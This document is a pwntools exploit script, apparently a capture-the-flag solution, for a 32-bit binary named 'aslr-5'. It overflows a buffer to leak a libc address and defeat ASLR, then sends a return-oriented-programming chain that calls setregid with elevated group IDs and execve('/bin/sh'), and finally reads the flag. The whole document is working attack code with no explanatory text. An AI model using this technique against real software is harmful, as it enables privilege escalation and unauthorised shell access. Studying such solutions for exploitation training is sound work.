from pwn import *
import re

io = process('./aslr-5')

#io = gdb.debug('./aslr-5', '''
#               break *0x0804856b
#               continue
#               ''')

elf = ELF('./aslr-5')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')

# call check_function to leak address
offset = 140
payload = b"A" * offset
payload += p32(elf.symbols['check_function'])
payload += p32(elf.symbols['input_func'])

io.sendlineafter(b"name:", payload)
io.recvuntil(b"some?:")

# parse the leaked address
leaks = io.recvline().split()
leak = int(leaks[10], 16)
libc_base = leak - 0x213970 # calculated offset

# function addresses found wtih calculated base
setregid_addr = libc_base + libc.symbols['setregid']
bin_sh_addr = libc_base + next(libc.search(b"/bin/sh"))
exit_addr = libc_base + libc.symbols['exit']
execve_addr = libc_base + libc.symbols['execve']

# gadgets
pop_pop = 0x0804861a
ret = next(elf.search(asm('ret')))

io.recvuntil(b"name:")

# stack alignment
payload2 = b"A" * offset
payload2 += p32(ret)

# setregid(40204, 40204)
payload2 += p32(setregid_addr)
payload2 += p32(pop_pop)
payload2 += p32(40204) + p32(40204)

# execve("/bin/sh", 0, 0)
payload2 += p32(execve_addr)
payload2 += p32(libc.symbols['exit'])
payload2 += p32(bin_sh_addr)
payload2 += p32(0)
payload2 += p32(0)

io.sendline(payload2)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
